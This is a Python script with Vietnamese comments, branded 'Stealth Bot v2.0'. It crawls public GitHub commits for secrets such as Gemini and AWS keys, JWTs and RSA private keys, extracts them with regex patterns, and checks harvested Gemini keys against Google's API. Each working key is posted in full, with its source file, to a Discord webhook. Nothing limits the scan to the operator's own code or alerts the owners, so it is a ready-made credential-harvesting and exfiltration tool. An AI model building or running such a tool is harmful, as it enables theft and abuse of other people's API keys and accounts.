import os
import re
import sys
import time
import asyncio
import aiohttp
import requests
from bs4 import BeautifulSoup

# --- CẤU HÌNH ---
DISCORD_WEBHOOK = os.getenv('DISCORD_WEBHOOK_URL')
GITHUB_TOKEN = os.getenv('GITHUB_TOKEN') # Token mặc định của GHA thường đủ tốt, nhưng có thể thêm Personal Token nếu cần quyền cao hơn

# Từ khóa tìm kiếm (truyền vào từ command line hoặc hardcode ở đây)
SEARCH_KEYWORDS = ["api_key", "secret", "token", "password", "credential"]

# Pattern Regex "bắt cá rộng"
PATTERNS = {
    'gemini': r'AIza[0-9A-Za-z_-]{35}',
    'aws_access': r'AKIA[0-9A-Z]{16}',
    'jwt': r'eyJ[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}\.[A-Za-z0-9_-]{10,}',
    'rsa_key': r'-----BEGIN RSA PRIVATE KEY-----',
    'generic_secret': r'[a-zA-Z0-9_]{32,}' # Bắt các chuỗi dài vô danh
}

class ScannerBot:
    def __init__(self):
        self.session = None
        self.discord_webhook = DISCORD_WEBHOOK

    async def init(self):
        self.session = aiohttp.ClientSession()

    async def close(self):
        if self.session:
            await self.session.close()

    async def crawl_github_commits(self, keywords):
        """Quét tìm các commit chứa từ khóa nhạy cảm"""
        found_commits = []
        headers = {'Authorization': f'token {GITHUB_TOKEN}'}
        
        for kw in keywords:
            try:
                # Tìm kiếm commit public chứa từ khóa
                url = f"https://api.github.com/search/commits?q={kw}"
                resp = requests.get(url, headers=headers, timeout=10)
                if resp.status_code == 200:
                    data = resp.json().get('items', [])
                    # Lấy top 5 commit mỗi từ khóa để tránh rate limit
                    found_commits.extend(data[:5]) 
            except Exception as e:
                print(f"[!] Error crawling {kw}: {e}")
        
        # Loại bỏ trùng lặp theo SHA
        unique_commits = {c['sha']: c for c in found_commits}.values()
        return list(unique_commits)

    def extract_keys_from_diff(self, html_content):
        """Trích xuất key từ nội dung diff/raw"""
        keys_found = []
        soup = BeautifulSoup(html_content, 'html.parser')
        text = soup.get_text() # Lấy toàn bộ text từ HTML diff
        
        for k_type, pattern in PATTERNS.items():
            matches = re.findall(pattern, text)
            for m in matches:
                if len(m) > 10: # Lọc chuỗi rác ngắn
                    keys_found.append((k_type, m))
        return keys_found

    async def validate_gemini(self, key):
        """Test xem key Gemini có hoạt động không"""
        url = f"https://generativelanguage.googleapis.com/v1beta/models/gemini-pro:generateContent?key={key}"
        payload = {"contents": [{"parts": [{"text": "Hi"}], "role": "user"}]}
        try:
            async with self.session.post(url, json=payload, timeout=aiohttp.ClientTimeout(total=5)) as resp:
                return resp.status == 200
        except:
            return False

    async def send_discord(self, title, description, color=0x00FF00):
        """Gửi embed lên Discord. Màu xanh lá nếu thành công."""
        payload = {
            "embeds": [{
                "title": title,
                "description": description,
                "color": color,
                "footer": {"text": "Stealth Bot v2.0"},
                "timestamp": time.strftime('%Y-%m-%dT%H:%M:%SZ')
            }]
        }
        try:
            async with self.session.post(self.discord_webhook, json=payload) as resp:
                if resp.status != 204:
                    print(f"[!] Discord Error: {resp.status}")
        except Exception as e:
            print(f"[!] Send Error: {e}")

    async def run_scan(self, keywords):
        print(f"[*] Starting scan with keywords: {keywords}")
        commits = await self.crawl_github_commits(keywords)
        
        processed_keys = set()

        for commit in commits:
            sha = commit['sha']
            repo_name = commit['repository']['full_name']
            
            # Lấy danh sách file đã thay đổi trong commit đó
            files_url = f"https://api.github.com/repos/{repo_name}/commits/{sha}"
            files_resp = requests.get(files_url, headers={'Authorization': f'token {GITHUB_TOKEN}'})
            
            if files_resp.status_code == 200:
                files_data = files_resp.json().get('files', [])
                
                for file_info in files_data:
                    raw_url = file_info.get('raw_url')
                    if raw_url:
                        try:
                            content_resp = requests.get(raw_url, timeout=5)
                            if content_resp.ok:
                                keys = self.extract_keys_from_diff(content_resp.text)
                                
                                for k_type, k_val in keys:
                                    if k_val not in processed_keys:
                                        processed_keys.add(k_val)
                                        
                                        # Nếu là Gemini, validate thật
                                        if k_type == 'gemini':
                                            is_valid = await self.validate_gemini(k_val)
                                            if is_valid:
                                                print(f"[+] FOUND VALID KEY: {k_val}")
                                                desc = f"**Key:** `{k_val}`\n**Source:** [View File]({raw_url})"
                                                await self.send_discord("🔑 Valid API Key Found!", desc, 0x00FF00)
                                        else:
                                            # Các loại khác thì gửi cảnh báo chung (màu vàng/cam) hoặc bỏ qua tùy ý
                                            # Ở đây mình chỉ gửi màu xanh khi chắc chắn (Gemini) để đúng yêu cầu
                                            pass
                        except:
                            pass

async def main():
    # Đọc từ khóa từ argument dòng lệnh nếu có, nếu không thì dùng default
    keywords = sys.argv[1:] if len(sys.argv) > 1 else SEARCH_KEYWORDS
    
    bot = ScannerBot()
    await bot.init()
    try:
        await bot.run_scan(keywords)
    finally:
        await bot.close()

if __name__ == "__main__":
    asyncio.run(main())
